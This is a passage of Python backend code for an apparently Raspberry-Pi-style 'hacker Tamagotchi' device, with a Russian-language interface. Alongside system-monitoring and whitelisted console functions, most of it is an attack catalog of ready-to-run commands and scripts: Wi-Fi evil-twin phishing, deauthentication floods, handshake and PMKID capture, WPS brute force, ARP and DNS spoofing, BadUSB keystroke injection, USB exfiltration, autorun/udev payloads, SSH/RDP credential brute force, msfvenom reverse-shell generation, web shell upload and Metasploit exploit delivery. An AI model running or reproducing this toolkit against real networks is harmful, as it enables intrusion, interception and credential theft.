            "tx_bytes": int(tx) if tx.isdigit() else None,
        })
    return interfaces


def _top_processes(limit: int = 8) -> list[dict]:
    if not which("ps"):
        return []
    raw = run(
        ["ps", "-eo", "pid,comm,%cpu,%mem,stat", "--sort=-%cpu", "--no-headers"],
        check=False, timeout=15,
    )
    processes: list[dict] = []
    for line in raw.splitlines()[:limit]:
        parts = line.split()
        if len(parts) < 5:
            continue
        try:
            cpu = float(parts[2])
            memory = float(parts[3])
        except ValueError:
            continue
        processes.append({
            "pid": parts[0], "command": parts[1], "cpu": cpu,
            "memory": memory, "state": parts[4],
        })
    return processes


def _running_services() -> int | None:
    if not which("systemctl"):
        return None
    raw = run(
        ["systemctl", "list-units", "--type=service", "--state=running",
         "--no-legend", "--no-pager"],
        check=False, timeout=15,
    )
    return len([line for line in raw.splitlines() if line.strip()])


def system_metrics() -> dict:
    mem = _meminfo()
    total_kb = mem.get("MemTotal", 0)
    available_kb = mem.get("MemAvailable", mem.get("MemFree", 0))
    used_kb = max(total_kb - available_kb, 0)
    swap_total_kb = mem.get("SwapTotal", 0)
    swap_used_kb = max(swap_total_kb - mem.get("SwapFree", swap_total_kb), 0)

    load = _load_average()
    cpu_usage = _cpu_usage()
    zones = _thermal_zones()
    disks: list[dict] = []
    seen_mounts: set[str] = set()
    for mount in ("/", "/tmp", "/home", "/opt/tamagotchi"):
        disk = _disk_usage(mount)
        if disk and disk["mount"] not in seen_mounts:
            seen_mounts.add(disk["mount"])
            disks.append(disk)

    addresses = run(["hostname", "-I"], check=False).split()
    users = [line for line in run(["who"], check=False).splitlines() if line.strip()]
    uptime = _uptime_seconds()
    root_disk = next((disk for disk in disks if disk["mount"] == "/"), None)
    cpu_count = os.cpu_count() or 1

    metrics: dict = {
        "time": time.strftime("%Y-%m-%d %H:%M:%S %Z"),
        "hostname": socket.gethostname(),
        "os": _os_pretty_name(),
        "kernel": os.uname().release if hasattr(os, "uname") else "?",
        "architecture": os.uname().machine if hasattr(os, "uname") else "?",
        "python": sys.version.split()[0],
        "web_url": f"https://{addresses[0] if addresses else 'localhost'}:{PORT}/",
        "api_token": "включён" if TOKEN else "отключён",
        "uptime": {
            "seconds": int(uptime) if uptime is not None else None,
            "text": _uptime(),
        },
        "cpu": {
            "model": _cpu_model(),
            "cores": cpu_count,
            "usage": cpu_usage,
            "load": load,
        },
        "memory": {
            "total_kb": total_kb, "available_kb": available_kb, "used_kb": used_kb,
            "total_mb": _mb(total_kb), "available_mb": _mb(available_kb),
            "used_mb": _mb(used_kb), "percent": _percent(used_kb, total_kb),
        },
        "swap": {
            "total_kb": swap_total_kb, "used_kb": swap_used_kb,
            "total_mb": _mb(swap_total_kb), "used_mb": _mb(swap_used_kb),
            "percent": _percent(swap_used_kb, swap_total_kb),
        },
        "temperature": _temperature(),
        "thermal_zones": zones,
        "disks": disks,
        "root_disk": root_disk,
        "network": {
            "addresses": addresses,
            "interfaces": _network_interfaces(),
        },
        "services_running": _running_services(),
        "users_online": len(users),
        "processes": _top_processes(),
    }

    lines = [
        "=== SYSTEM ===",
        f"Хост       : {metrics['hostname']}",
        f"ОС         : {metrics['os']}",
        f"Ядро / арх.: {metrics['kernel']} / {metrics['architecture']}",
        f"Uptime     : {metrics['uptime']['text']}",
        f"CPU        : {metrics['cpu']['model']} ({cpu_count} ядер), "
        f"загрузка {cpu_usage if cpu_usage is not None else 'н/д'}%",
        f"Load avg   : {load['1']} / {load['5']} / {load['15']}",
        f"Память     : {_mb(used_kb)} / {_mb(total_kb)} MB "
        f"({metrics['memory']['percent']}%)",
        f"Swap       : {_mb(swap_used_kb)} / {_mb(swap_total_kb)} MB",
        f"Температура: {metrics['temperature']}",
    ]
    for disk in disks:
        lines.append(
            f"Диск {disk['mount']:<16}: {disk['used_gb']} / {disk['total_gb']} "
            f"GB ({disk['percent']}%)"
        )
    lines.append(f"IP         : {' '.join(addresses) or 'н/д'}")
    lines.append(
        f"Сервисы    : "
        f"{metrics['services_running'] if metrics['services_running'] is not None else 'н/д'} запущено"
    )
    lines.append(f"Пользователи: {len(users)} онлайн")
    metrics["output"] = "\n".join(lines)
    return metrics


# --------------------------------------------------------------------------- #
# Settings / console / info
# --------------------------------------------------------------------------- #

def _os_pretty_name() -> str:
    try:
        text = Path("/etc/os-release").read_text(encoding="utf-8", errors="replace")
    except OSError:
        return platform_fallback()
    for line in text.splitlines():
        if line.startswith("PRETTY_NAME="):
            return line.split("=", 1)[1].strip().strip('"')
    return platform_fallback()


def platform_fallback() -> str:
    return f"{sys.platform} {sys.version.split()[0]}"


def _uptime() -> str:
    try:
        seconds = float(Path("/proc/uptime").read_text().split()[0])
    except (OSError, ValueError, IndexError):
        return "?"
    days, remainder = divmod(int(seconds), 86400)
    hours, remainder = divmod(remainder, 3600)
    minutes, secs = divmod(remainder, 60)
    return f"{days}d {hours:02d}h {minutes:02d}m {secs:02d}s"


def _temperature() -> str:
    candidates = [
        "/sys/class/thermal/thermal_zone0/temp",
        "/sys/class/thermal/thermal_zone1/temp",
    ]
    for name in candidates:
        try:
            value = int(Path(name).read_text().strip())
            return f"{value / 1000:.1f} °C"
        except (OSError, ValueError):
            continue
    return "н/д"


def _memory() -> str:
    info = {}
    try:
        for line in Path("/proc/meminfo").read_text().splitlines():
            key, _, value = line.partition(":")
            info[key] = value.strip()
    except OSError:
        return "н/д"
    total = info.get("MemTotal", "?").replace(" kB", "")
    available = info.get("MemAvailable", "?").replace(" kB", "")
    return f"{available} / {total} kB доступно"


def settings_info() -> str:
    hostname = socket.gethostname()
    kernel = os.uname().release if hasattr(os, "uname") else "?"
    arch = os.uname().machine if hasattr(os, "uname") else "?"
    disk = shutil.disk_usage("/")
    addresses = run(["hostname", "-I"], check=False) or "?"
    primary_ip = addresses.split()[0] if addresses.split() else "localhost"
    plain_http = (
        f"http://{primary_ip}:{HTTP_PORT}/"
        if HTTP_PORT and HTTP_PORT != PORT
        else "отключён (TAMA_HTTP_PORT=0)"
    )
    lines = [
        "=== H4CK3R T4M4G0TCH1 ===",
        f"Хост          : {hostname}",
        f"ОС            : {_os_pretty_name()}",
        f"Ядро / арх.   : {kernel} / {arch}",
        f"Uptime        : {_uptime()}",
        f"Температура   : {_temperature()}",
        f"Память        : {_memory()}",
        f"Диск /        : {disk.used // 1024**3} ГБ из {disk.total // 1024**3} ГБ "
        f"({100 * disk.used // disk.total}%)",
        f"IP            : {addresses}",
        f"Python        : {sys.version.split()[0]}",
        f"Web HTTPS     : https://{primary_ip}:{PORT}/",
        f"Web HTTP      : {plain_http}",
        f"API token     : {'включён' if TOKEN else 'отключён (TAMA_TOKEN не задан)'}",
    ]
    return "\n".join(lines)


CONSOLE_COMMANDS: dict[str, list[str]] = {
    "uptime": ["uptime"],
    "whoami": ["whoami"],
    "kernel": ["uname", "-a"],
    "ip": ["ip", "-br", "a"],
    "routes": ["ip", "route"],
    "disk": ["df", "-h"],
    "memory": ["free", "-h"],
    "usb": ["lsusb"],
    "block": ["lsblk"],
    "processes": ["ps", "aux", "--sort", "-%CPU"],
    "wifi": ["iw", "dev"],
    "services": ["systemctl", "list-units", "--type=service", "--no-pager"],
    "temperature": ["sh", "-c", "cat /sys/class/thermal/thermal_zone*/temp 2>/dev/null"],
    "connections": ["ss", "-tulpn"],
    "dmesg": ["dmesg", "-T"],
    "internet": ["sh", "-c", "ping -c 3 -W 2 1.1.1.1"],
}


def settings_exec(data: dict) -> str:
    key = str(data.get("command") or data.get("cmd") or "").strip()
    command = CONSOLE_COMMANDS.get(key)
    if command is None:
        raise ApiError(
            "Команда не в списке разрешённых. Доступно: "
            + ", ".join(CONSOLE_COMMANDS)
        )
    output = run(command, timeout=20, check=False)
    if key == "dmesg":
        output = "\n".join(output.splitlines()[-200:])
    return output or "(пустой вывод)"


def _process_matches(pattern: str) -> bool:
    """True if a process cmdline matches pattern (pgrep without shell)."""
    if not which("pgrep"):
        return False
    output = run(["pgrep", "-f", pattern], timeout=5, check=False)
    return bool(output.strip()) and not output.startswith("команда не найдена")


def desktop_status() -> dict:
    """State of the real XFCE desktop / fullscreen web-shell session."""
    mode = "web"
    try:
        saved = SESSION_MODE_FILE.read_text(encoding="utf-8").strip()
        if saved in ("web", "desktop"):
            mode = saved
    except OSError:
        pass

    xfce = which("xfce4-session") or which("startxfce4")
    return {
        "mode": mode,
        "desktop_env": "XFCE" if xfce else "не установлен",
        "desktop_installed": bool(xfce),
        "switch_installed": SESSION_SWITCH.is_file(),
        "session_running": _process_matches("[t]ama-shell-session"),
        "kiosk_running": _process_matches("tamagotchi-chromium"),
        "display": os.environ.get("DISPLAY", ":0"),
        "mode_file": str(SESSION_MODE_FILE),
    }


def desktop_switch(data: dict) -> dict:
    """Switch the graphical session between the web shell and XFCE."""
    mode = str(data.get("mode") or "").strip().lower()
    if mode not in ("web", "desktop"):
        raise ApiError("mode должен быть 'web' или 'desktop'")
    if not SESSION_SWITCH.is_file():
        raise ApiError(
            "Переключатель сессии не установлен. Запустите "
            "install-all.sh --gui на плате."
        )
    output = run([str(SESSION_SWITCH), mode], timeout=15, check=False)
    time.sleep(0.2)
    result = desktop_status()
    result["output"] = output or f"Режим переключён: {mode}"
    return result


# --------------------------------------------------------------------------- #
# Attack playbooks (whitelist only, no arbitrary shell from the browser)
# --------------------------------------------------------------------------- #

# Каждая атака описана декларативно: UI получает каталог через
# /api/attacks/list, а запуск идёт только через /api/attacks/run по имени.
# Плейсхолдеры в argv/script заменяются AFTER валидации параметра.
ATTACKS: dict[str, dict] = {
    "evil_twin": {
        "category": "wireless",
        "title": "Evil Twin",
        "description": "Подмена точки доступа: hostapd-wpe / wifiphisher / fluxion.",
        "default_variant": "wifiphisher",
        "params": {
            "iface": {"label": "Интерфейс", "type": "iface", "default": "wlan0mon"},
            "ssid": {"label": "SSID", "type": "text", "default": "FreeWiFi"},
            "config": {"label": "Конфиг hostapd-wpe", "type": "path",
                       "default": "/etc/hostapd-wpe/hostapd-wpe.conf"},
        },
        "variants": {
            "hostapd-wpe": {
                "argv": ["hostapd-wpe", "{config}"],
                "params": ["config"],
                "requires": ["hostapd-wpe"],
                "note": "Нужен настроенный конфиг с сертификатом и DHCP/DNS.",
            },
            "wifiphisher": {
                "argv": ["wifiphisher", "--essid", "{ssid}", "--interface", "{iface}"],
                "params": ["ssid", "iface"],
                "requires": ["wifiphisher"],
                "note": "Интерфейс должен быть в monitor mode.",
            },
            "fluxion": {
                "argv": ["bash", "/opt/fluxion/fluxion.sh"],
                "params": [],
                "requires": ["bash"],
                "note": "Проверьте путь к fluxion.sh на плате.",
            },
        },
    },
    "deauth_flood": {
        "category": "wireless",
        "title": "Deauth Flood",
        "description": "aireplay-ng --deauth 100 -a [BSSID] -c [CLIENT]",
        "default_variant": "aireplay-ng",
        "params": {
            "iface": {"label": "Интерфейс", "type": "iface", "default": "wlan0mon"},
            "bssid": {"label": "BSSID точки", "type": "mac", "placeholder": "AA:BB:CC:DD:EE:FF"},
            "client": {"label": "MAC клиента", "type": "mac", "placeholder": "11:22:33:44:55:66"},
            "count": {"label": "Пакетов", "type": "count", "default": "100"},
        },
        "variants": {
            "aireplay-ng": {
                "argv": ["aireplay-ng", "--deauth", "{count}", "-a", "{bssid}",
                         "-c", "{client}", "{iface}"],
                "params": ["count", "bssid", "client", "iface"],
                "requires": ["aireplay-ng"],
                "note": "Требуется monitor mode и пакеты aircrack-ng.",
            },
        },
    },
    "handshake_sniffing": {
        "category": "wireless",
        "title": "Handshake Sniffing",
        "description": "airodump-ng -c [CH] --bssid [BSSID] -w capture wlan0mon",
        "default_variant": "airodump-ng",
        "params": {
            "iface": {"label": "Интерфейс", "type": "iface", "default": "wlan0mon"},
            "channel": {"label": "Канал", "type": "channel", "default": "1"},
            "bssid": {"label": "BSSID точки", "type": "mac", "placeholder": "AA:BB:CC:DD:EE:FF"},
        },
        "variants": {
            "airodump-ng": {
                "argv": ["airodump-ng", "-c", "{channel}", "--bssid", "{bssid}",
                         "-w", "capture", "{iface}"],
                "params": ["channel", "bssid", "iface"],
                "requires": ["airodump-ng"],
                "note": "Файлы capture-*.cap сохраняются в /opt/tamagotchi.",
            },
        },
    },
    "pmkid_harvesting": {
        "category": "wireless",
        "title": "PMKID Harvesting",
        "description": "hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1",
        "default_variant": "hcxdumptool",
        "params": {
            "iface": {"label": "Интерфейс", "type": "iface", "default": "wlan0mon"},
        },
        "variants": {
            "hcxdumptool": {
                "argv": ["hcxdumptool", "-i", "{iface}", "-o", "dump.pcapng",
                         "--enable_status=1"],
                "params": ["iface"],
                "requires": ["hcxdumptool"],
                "note": "Остановите по таймауту, затем конвертируйте через hcxpcapngtool.",
            },
        },
    },
    "wps_bruteforce": {
        "category": "wireless",
        "title": "WPS PIN Bruteforce",
        "description": "reaver -i wlan0mon -b [BSSID] -vv",
        "default_variant": "reaver",
        "params": {
            "iface": {"label": "Интерфейс", "type": "iface", "default": "wlan0mon"},
            "bssid": {"label": "BSSID точки", "type": "mac", "placeholder": "AA:BB:CC:DD:EE:FF"},
        },
        "variants": {
            "reaver": {
                "argv": ["reaver", "-i", "{iface}", "-b", "{bssid}", "-vv"],
                "params": ["iface", "bssid"],
                "requires": ["reaver"],
                "note": "Работает только против точек с включённым WPS.",
            },
        },
    },
    "arp_scan": {
        "category": "network",
        "title": "ARP Scan",
        "description": "arp-scan --localnet / netdiscover -r 192.168.1.0/24",
        "default_variant": "arp-scan",
        "params": {
            "network": {"label": "Подсеть", "type": "network", "default": "192.168.1.0/24"},
        },
        "variants": {
            "arp-scan": {
                "argv": ["arp-scan", "--localnet", "-q"],
                "params": [],
                "requires": ["arp-scan"],
                "note": "Сканирует сеть интерфейса по умолчанию.",
            },
            "netdiscover": {
                "argv": ["netdiscover", "-r", "{network}"],
                "params": ["network"],
                "requires": ["netdiscover"],
                "note": "Пассивный/активный ARP-обзор указанной подсети.",
            },
        },
    },
    "nmap_port_scan": {
        "category": "network",
        "title": "Nmap Port Scan",
        "description": "nmap -sS -sV -O 192.168.1.0/24",
        "default_variant": "nmap",
        "params": {
            "network": {"label": "Цель / подсеть", "type": "network", "default": "192.168.1.0/24"},
        },
        "variants": {
            "nmap": {
                "argv": ["nmap", "-sS", "-sV", "-O", "{network}"],
                "params": ["network"],
                "requires": ["nmap"],
                "note": "SYN-сканирование требует root (сервис tamagotchi уже root).",
            },
        },
    },
    "arp_spoofing": {
        "category": "network",
        "title": "ARP Spoofing",
        "description": "arpspoof -i eth0 -t [TARGET_IP] [GATEWAY_IP]",
        "default_variant": "arpspoof",
        "params": {
            "iface": {"label": "Интерфейс", "type": "iface", "default": "eth0"},
            "target": {"label": "IP цели", "type": "host", "placeholder": "192.168.1.50"},
            "gateway": {"label": "IP шлюза", "type": "host", "default": "192.168.1.1"},
        },
        "variants": {
            "arpspoof": {
                "argv": ["arpspoof", "-i", "{iface}", "-t", "{target}", "{gateway}"],
                "params": ["iface", "target", "gateway"],
                "requires": ["arpspoof"],
                "note": "Для MITM дополнительно включите ip_forward.",
            },
        },
    },
    "dns_spoofing": {
        "category": "network",
        "title": "DNS Spoofing",
        "description": "dnsspoof -i eth0 -f hosts.txt",
        "default_variant": "dnsspoof",
        "params": {
            "iface": {"label": "Интерфейс", "type": "iface", "default": "eth0"},
            "hosts": {"label": "Файл hosts", "type": "path", "default": "hosts.txt"},
        },
        "variants": {
            "dnsspoof": {
                "argv": ["dnsspoof", "-i", "{iface}", "-f", "{hosts}"],
                "params": ["iface", "hosts"],
                "requires": ["dnsspoof"],
                "note": "Файл формата hosts должен быть в /opt/tamagotchi или /tmp.",
            },
        },
    },
    "badusb": {
        "category": "usb",
        "title": "BadUSB (HID Injection)",
        "description": "Настройка configfs (/sys/kernel/config/usb_gadget/) + скрипт",
        "default_variant": "configfs",
        "params": {
            "payload": {"label": "Payload-скрипт", "type": "path",
                        "default": "/tmp/tamagotchi-attacks/payload.sh"},
        },
        "variants": {
            "configfs": {
                "requires": ["bash"],
                "params": ["payload"],
                "note": "Работает только если ядро собрано с USB Gadget configfs.",
                "script": """#!/bin/bash
set -euo pipefail
G=/sys/kernel/config/usb_gadget/tamagotchi
KB=/dev/hidg0
command -v modprobe >/dev/null 2>&1 && modprobe libcomposite || true
if ! mountpoint -q /sys/kernel/config; then
  mount -t configfs none /sys/kernel/config || true
fi
if [ ! -d /sys/kernel/config/usb_gadget ]; then
  echo "USB Gadget configfs недоступен (модуль libcomposite не загружен)"; exit 1
fi
UDC=$(ls /sys/class/udc 2>/dev/null | head -n1 || true)
if [ -z "$UDC" ]; then
  echo "Нет UDC: OTG-порт не в peripheral-режиме (overlay usb-otg)"; exit 1
fi
if [ -d "$G" ]; then
  echo "" > "$G/UDC" 2>/dev/null || true
  rm -f "$G/configs/c.1/hid.usb0" 2>/dev/null || true
  rmdir "$G/functions/hid.usb0" 2>/dev/null || true
  rmdir "$G/configs/c.1/strings/0x409" 2>/dev/null || true
  rmdir "$G/configs/c.1" 2>/dev/null || true
  rmdir "$G/strings/0x409" 2>/dev/null || true
  rmdir "$G" 2>/dev/null || true
fi
mkdir -p "$G"
echo 0x1d6b > "$G/idVendor"
echo 0x0104 > "$G/idProduct"
echo 0x0200 > "$G/bcdUSB"
echo 0x0100 > "$G/bcdDevice"
mkdir -p "$G/strings/0x409" "$G/configs/c.1/strings/0x409"
echo "H4CK3R" > "$G/strings/0x409/manufacturer"
echo "T4M4G0TCH1 Keyboard" > "$G/strings/0x409/product"
echo "TAMA0001" > "$G/strings/0x409/serialnumber"
echo "HID Keyboard" > "$G/configs/c.1/strings/0x409/configuration"
echo 250 > "$G/configs/c.1/MaxPower"
mkdir -p "$G/functions/hid.usb0"
echo 1 > "$G/functions/hid.usb0/protocol"
echo 0 > "$G/functions/hid.usb0/subclass"
echo 8 > "$G/functions/hid.usb0/report_length"
printf '\\x05\\x01\\x09\\x06\\xa1\\x01\\x05\\x07\\x19\\xe0\\x29\\xe7\\x15\\x00\\x25\\x01\\x75\\x01\\x95\\x08\\x81\\x02\\x95\\x01\\x75\\x08\\x81\\x03\\x95\\x05\\x75\\x01\\x05\\x08\\x19\\x01\\x29\\x05\\x91\\x02\\x95\\x01\\x75\\x03\\x91\\x03\\xc0' > "$G/functions/hid.usb0/report_desc"
ln -sf "$G/functions/hid.usb0" "$G/configs/c.1/hid.usb0"
echo "$UDC" > "$G/UDC"
echo "BadUSB HID активен на $UDC (device: $KB)"
i=0
while [ ! -e "$KB" ] && [ "$i" -lt 40 ]; do sleep 0.1; i=$((i+1)); done
if [ -f "{payload}" ]; then bash "{payload}"; else echo "Создайте payload: {payload} (HID-отчёты пишутся в $KB)"; fi
""",
            },
        },
    },
    "data_exfiltration": {
        "category": "usb",
        "title": "Data Exfiltration (Storage)",
        "description": "Эмуляция Mass Storage (USB Gadget) + фоновый скрипт",
        "default_variant": "mass-storage",
        "params": {
            "image": {"label": "Образ", "type": "path",
                      "default": "/tmp/tamagotchi-attacks/exfil.img"},
        },
        "variants": {
            "mass-storage": {
                "requires": ["bash", "dd"],
                "params": ["image"],
                "note": "Образ создаётся в /tmp; примонтируйте его на другом ПК.",
                "script": """#!/bin/bash
set -euo pipefail
G=/sys/kernel/config/usb_gadget/tamagotchi-storage
command -v modprobe >/dev/null 2>&1 && modprobe libcomposite || true
if ! mountpoint -q /sys/kernel/config; then
  mount -t configfs none /sys/kernel/config || true
fi
if [ ! -d /sys/kernel/config/usb_gadget ]; then
  echo "USB Gadget configfs недоступен (модуль libcomposite не загружен)"; exit 1
fi
UDC=$(ls /sys/class/udc 2>/dev/null | head -n1 || true)
if [ -z "$UDC" ]; then
  echo "Нет UDC: OTG-порт не в peripheral-режиме (overlay usb-otg)"; exit 1
fi
mkdir -p "$(dirname "{image}")"
[ -f "{image}" ] || dd if=/dev/zero of="{image}" bs=1M count=64 status=none
if [ -d "$G" ]; then
  echo "" > "$G/UDC" 2>/dev/null || true
  rm -f "$G/configs/c.1/mass_storage.usb0" 2>/dev/null || true
  rmdir "$G/functions/mass_storage.usb0/lun.0" 2>/dev/null || true
  rmdir "$G/functions/mass_storage.usb0" 2>/dev/null || true
  rmdir "$G/configs/c.1/strings/0x409" 2>/dev/null || true
  rmdir "$G/configs/c.1" 2>/dev/null || true
  rmdir "$G/strings/0x409" 2>/dev/null || true
  rmdir "$G" 2>/dev/null || true
fi
mkdir -p "$G"
echo 0x1d6b > "$G/idVendor"
echo 0x0104 > "$G/idProduct"
echo 0x0200 > "$G/bcdUSB"
echo 0x0100 > "$G/bcdDevice"
mkdir -p "$G/strings/0x409" "$G/configs/c.1/strings/0x409"
echo "H4CK3R" > "$G/strings/0x409/manufacturer"
echo "T4M4G0TCH1 Storage" > "$G/strings/0x409/product"
echo "TAMA0002" > "$G/strings/0x409/serialnumber"
echo "Mass Storage" > "$G/configs/c.1/strings/0x409/configuration"
echo 250 > "$G/configs/c.1/MaxPower"
mkdir -p "$G/functions/mass_storage.usb0/lun.0"
echo "{image}" > "$G/functions/mass_storage.usb0/lun.0/file"
echo 1 > "$G/functions/mass_storage.usb0/lun.0/removable"
ln -sf "$G/functions/mass_storage.usb0" "$G/configs/c.1/mass_storage.usb0"
echo "$UDC" > "$G/UDC"
echo "Mass Storage активен на $UDC, образ: {image}"
""",
            },
        },
    },
    "autorun_payload": {
        "category": "usb",
        "title": "Autorun Payload",
        "description": "Создание autorun.inf / скриптов udev",
        "default_variant": "prepare",
        "params": {
            "payload": {"label": "Payload", "type": "path",
                        "default": "/tmp/tamagotchi-attacks/payload.sh"},
        },
        "variants": {
            "prepare": {
                "requires": ["bash"],
                "params": ["payload"],
                "note": "Правило udev сохраняется в /tmp и НЕ ставится в /etc автоматически.",
                "script": """#!/bin/bash
set -eu
D=/tmp/tamagotchi-attacks
mkdir -p "$D"
cat > "$D/autorun.inf" <<'EOF'
[autorun]
open=payload.sh
shell\\open\\command=payload.sh
EOF
cat > "$D/99-tamagotchi.rules" <<'EOF'
ACTION=="add", SUBSYSTEM=="block", RUN+="{payload}"
EOF
echo "Подготовлено: $D/autorun.inf и $D/99-tamagotchi.rules"
[ -f "{payload}" ] || echo "Создайте {payload} вручную"
""",
            },
        },
    },
    "credential_bruteforce": {
        "category": "remote",
        "title": "Credential Bruteforce (SSH/RDP)",
        "description": "hydra -L users.txt -P pass.txt ssh://[TARGET_IP] / crowbar",
        "default_variant": "hydra",
        "params": {
            "target": {"label": "IP цели", "type": "host", "placeholder": "192.168.1.50"},
            "users": {"label": "Список логинов", "type": "path", "default": "users.txt"},
            "passwords": {"label": "Список паролей", "type": "path", "default": "pass.txt"},
            "service": {"label": "Сервис", "type": "service", "default": "ssh"},
        },
        "variants": {
            "hydra": {
                "argv": ["hydra", "-L", "{users}", "-P", "{passwords}",
                         "{service}://{target}"],
                "params": ["users", "passwords", "service", "target"],
                "requires": ["hydra"],
                "note": "service: ssh, rdp, ftp, http, smtp и т.п.",
            },
            "crowbar": {
                "argv": ["crowbar", "-b", "{target}", "-t", "rdp", "-p", "{passwords}"],
                "params": ["target", "passwords"],
                "requires": ["crowbar"],
                "note": "Crowbar ориентирован на RDP и читает пользователей из pass.txt.",
            },
        },
    },
    "reverse_shell": {
        "category": "remote",
        "title": "Reverse Shell Dropper",
        "description": "msfvenom -p linux/x64/shell_reverse_tcp LHOST=[RENEGADE_IP] LPORT=4444",
        "default_variant": "msfvenom",
        "params": {
            "lhost": {"label": "LHOST", "type": "host", "default": "192.168.1.44"},
            "lport": {"label": "LPORT", "type": "port", "default": "4444"},
            "output": {"label": "Файл", "type": "path",
                       "default": "/tmp/tamagotchi-attacks/reverse.elf"},
        },
        "variants": {
            "msfvenom": {
                "argv": ["msfvenom", "-p", "linux/x64/shell_reverse_tcp",
                         "LHOST={lhost}", "LPORT={lport}", "-f", "elf", "-o", "{output}"],
                "params": ["lhost", "lport", "output"],
                "requires": ["msfvenom"],
                "note": "Перед запуском поднимите слушатель: nc -lvnp 4444.",
            },
        },
    },
    "web_shell_upload": {
        "category": "remote",
        "title": "Web Shell Upload",
        "description": "curl / wget / custom python script",
        "default_variant": "curl",
        "params": {
            "url": {"label": "URL загрузки", "type": "url",
                    "placeholder": "http://192.168.1.50/upload.php"},
            "shell": {"label": "Файл shell", "type": "path",
                      "default": "/tmp/tamagotchi-attacks/shell.php"},
        },
        "variants": {
            "curl": {
                "argv": ["curl", "-F", "file=@{shell}", "{url}"],
                "params": ["shell", "url"],
                "requires": ["curl"],
                "note": "Файл shell.php должен существовать заранее.",
            },
            "wget": {
                "argv": ["wget", "--post-file={shell}", "{url}"],
                "params": ["shell", "url"],
                "requires": ["wget"],
                "note": "Wget отправляет тело файла как POST.",
            },
            "python": {
                "requires": ["python3"],
                "params": ["shell", "url"],
                "note": "Генерирует статный загрузчик в /tmp/tamagotchi-attacks/uploader.py.",
                "script": """#!/bin/bash
set -eu
mkdir -p /tmp/tamagotchi-attacks
cat > /tmp/tamagotchi-attacks/uploader.py <<'EOF'
import sys, urllib.request
path, url = sys.argv[1], sys.argv[2]
with open(path, 'rb') as fh:
    data = fh.read()
req = urllib.request.Request(url, data=data, method='POST')
print(urllib.request.urlopen(req, timeout=20).read().decode('utf-8', 'replace'))
EOF
python3 /tmp/tamagotchi-attacks/uploader.py "{shell}" "{url}"
""",
            },
        },
    },
    "exploit_delivery": {
        "category": "remote",
        "title": "Exploit Delivery",
        "description": "Metasploit Framework / searchsploit + curl",
        "default_variant": "searchsploit",
        "params": {
            "query": {"label": "Поиск / exploit", "type": "text", "default": "openssh"},
            "url": {"label": "URL", "type": "url", "default": "http://192.168.1.50/exploit"},
        },
        "variants": {
            "searchsploit": {
                "argv": ["searchsploit", "{query}"],
                "params": ["query"],
                "requires": ["searchsploit"],
                "note": "Локальный поиск exploit-db, без активного воздействия.",
            },
            "curl": {
                "argv": ["curl", "-O", "{url}"],
                "params": ["url"],
                "requires": ["curl"],
                "note": "Скачивает файл в текущий каталог.",
            },
            "msfconsole": {
                "argv": ["msfconsole", "-q", "-x", "use {query}"],
                "params": ["query"],
                "requires": ["msfconsole"],
                "note": "Укажите полный путь exploit'а, например exploit/linux/ssh/... .",
            },
        },
    },
}


def _attack_template(text: str, values: dict[str, str]) -> str:
    """Replace only known {lowercase} placeholders; keep shell ${UPPER} vars."""
    def repl(match: re.Match) -> str:
        name = match.group(1)
        return values.get(name, match.group(0))
    return re.sub(r"\{([a-z_][a-z0-9_]*)\}", repl, text)


def _validate_attack_param(name: str, value, kind: str) -> str:
    text = str(value if value is not None else "").strip()
    if kind == "mac":
        if not re.fullmatch(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}", text):
            raise ApiError(f"{name}: нужен MAC вида AA:BB:CC:DD:EE:FF")
        return text
    if kind in ("ip", "host"):
        try:
            return str(ipaddress.ip_address(text))
        except ValueError:
            if kind == "ip":
                raise ApiError(f"{name}: неверный IP-адрес") from None
        if not re.fullmatch(r"[A-Za-z0-9.-]{1,253}", text):
            raise ApiError(f"{name}: неверный host")
        return text
    if kind == "network":
        try:
            return str(ipaddress.ip_network(text, strict=False))
        except ValueError:
            raise ApiError(f"{name}: неверная подсеть") from None
    if kind == "iface":
        if not re.fullmatch(r"[A-Za-z0-9_.-]{1,16}", text):
            raise ApiError(f"{name}: неверное имя интерфейса")
        return text
    if kind in ("channel", "port", "count"):
        try:
            number = int(text)
        except ValueError:
            raise ApiError(f"{name}: нужно число") from None
        low, high = {
            "channel": (1, 196),
            "port": (1, 65535),
            "count": (1, 1000),
        }[kind]
        if not low <= number <= high:
            raise ApiError(f"{name}: диапазон {low}..{high}")
        return str(number)
    if kind == "path":
        if not re.fullmatch(r"[A-Za-z0-9_./-]{1,200}", text) or ".." in text:
            raise ApiError(f"{name}: небезопасный путь")
        return text
    if kind == "url":
        if not re.fullmatch(r"https?://[A-Za-z0-9_.:\-/=?&%]+", text):
            raise ApiError(f"{name}: ожидался http(s) URL")
        return text
    if kind == "service":
        if not re.fullmatch(r"[a-z0-9-]{1,24}", text):
            raise ApiError(f"{name}: неверное имя сервиса")
        return text
    # text
    text = re.sub(r"[\r\n]+", " ", text)[:64]
    if not text or not re.fullmatch(r"[A-Za-z0-9А-Яа-яЁё ._/-]+", text):
        raise ApiError(f"{name}: недопустимые символы")
    return text


def attack_catalog() -> list[dict]:
    result = []
    for attack_id, spec in ATTACKS.items():
        variants = list(spec["variants"])
        params: list[str] = []
        for variant in spec["variants"].values():
            for name in variant.get("params", []):
                if name not in params:
                    params.append(name)
        result.append({
            "id": attack_id,
            "category": spec["category"],
            "title": spec["title"],
            "description": spec["description"],
            "variants": variants,
            "default_variant": spec["default_variant"],
            "params": spec["params"],
            "param_list": params,
        })
    return result


def _attack_prepare(data: dict) -> dict:
    attack_id = str(data.get("attack") or "").strip()
    spec = ATTACKS.get(attack_id)
    if spec is None:
        raise ApiError("Атака не найдена: " + (attack_id or "(пусто)"))
    variant_name = str(data.get("variant") or spec["default_variant"]).strip()
    variant = spec["variants"].get(variant_name)
    if variant is None:
        raise ApiError(
            f"Неизвестный вариант {variant_name}. Доступно: "
            + ", ".join(spec["variants"])
        )

    params_in = data.get("params") or {}
    if not isinstance(params_in, dict):
        raise ApiError("params должен быть JSON-объектом")
    values: dict[str, str] = {}
    for name in variant.get("params", []):
        meta = spec["params"].get(name, {})
        raw = params_in.get(name, meta.get("default", ""))
        values[name] = _validate_attack_param(
            name, raw, meta.get("type", "text")
        )

    script_text = ""
    if "script" in variant:
        ATTACK_SCRIPT_DIR.mkdir(parents=True, exist_ok=True)
        script_text = _attack_template(variant["script"], values)
        script_path = ATTACK_SCRIPT_DIR / f"{attack_id}-{variant_name}.sh"
        script_path.write_text(script_text, encoding="utf-8")
        script_path.chmod(0o700)
